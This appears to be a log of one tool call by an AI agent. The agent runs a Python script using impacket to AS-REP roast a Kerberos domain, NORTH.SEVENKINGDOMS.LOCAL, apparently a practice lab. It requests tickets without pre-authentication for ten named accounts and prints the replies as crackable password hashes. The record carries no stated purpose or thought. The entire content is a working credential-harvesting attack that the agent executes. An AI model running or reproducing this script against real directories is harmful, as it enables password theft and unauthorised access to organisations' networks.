# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\nfrom impacket.krb5.constants import PrincipalNameType\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"\nusers=[\"brandon.stark\",\"samwell.tarly\",\"hodor\",\"arya.stark\",\"rickon.stark\",\"jeor.mormont\",\"sansa.stark\",\"sql_svc\",\"jon.snow\",\"vagrant\"]\nfor u in users:\n    try:\n        cn=Principal(u, type=PrincipalNameType.KRB_NT_PRINCIPAL.value)\n        sn=Principal(\"krbtgt/%s\"%DOMAIN, type=PrincipalNameType.KRB_NT_SRV_INST.value)\n        tgt, cipher, oldKey, sessionKey = getKerberosTGT(cn, \"\", DOMAIN, b\"\", b\"\", b\"\", KDC, requestPAC=False, serverName=sn)\n        raw=bytes(cipher)\n        print(\"$krb5asrep$23$%s@%s:%s$%s\" % (u, DOMAIN, raw[:16].hex(), raw[16:].hex()), flush=True)\n    except Exception as e:\n        msg=str(e).replace(\"\\n\",\" \")\n        print(\"USER %-16s -\u003e %s | %s\" % (u, type(e).__name__, msg[:110]), flush=True)\nPY","identifier":"asrep_roast_principal","timeout":180}}
```

